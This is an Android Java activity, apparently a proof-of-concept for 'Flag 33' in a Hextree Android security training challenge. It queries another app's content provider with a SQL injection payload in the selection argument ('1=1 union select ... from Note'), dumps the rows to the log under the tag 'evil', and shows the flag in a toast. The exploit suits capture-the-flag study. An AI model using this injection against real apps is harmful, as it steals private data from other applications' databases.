package com.example.HextreePOC;

import android.content.Intent;
import android.database.Cursor;
import android.net.Uri;
import android.os.Bundle;

import com.google.android.material.snackbar.Snackbar;

import androidx.appcompat.app.AppCompatActivity;

import android.util.Log;
import android.view.View;
import android.widget.Toast;

import androidx.navigation.NavController;
import androidx.navigation.Navigation;
import androidx.navigation.ui.AppBarConfiguration;
import androidx.navigation.ui.NavigationUI;

import com.example.HextreePOC.databinding.ActivityFlag332Binding;

public class Flag33_2 extends AppCompatActivity {

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_flag332);
        Intent intent = getIntent();
        Uri uri = intent.getData();
        Cursor cursor = getContentResolver().query(
                uri,
                new String[]{"name", "value"},
                "1=1 union select title, content from Note",
                null,
                null
        );

        if (cursor.moveToFirst()) {
            do {
                StringBuilder sb = new StringBuilder();
                for (int i = 0; i < cursor.getColumnCount(); i++) {
                    if (sb.length() > 0) {
                        sb.append(", ");
                    }
                    sb.append(cursor.getColumnName(i) + " = " + cursor.getString(i));
                }
                Log.d("evil", sb.toString());
                if (!sb.toString().contains("flag33")) {
                    continue;
                }
                Toast.makeText(this, sb.toString(), Toast.LENGTH_SHORT).show();
            } while (cursor.moveToNext());

        }
    }
}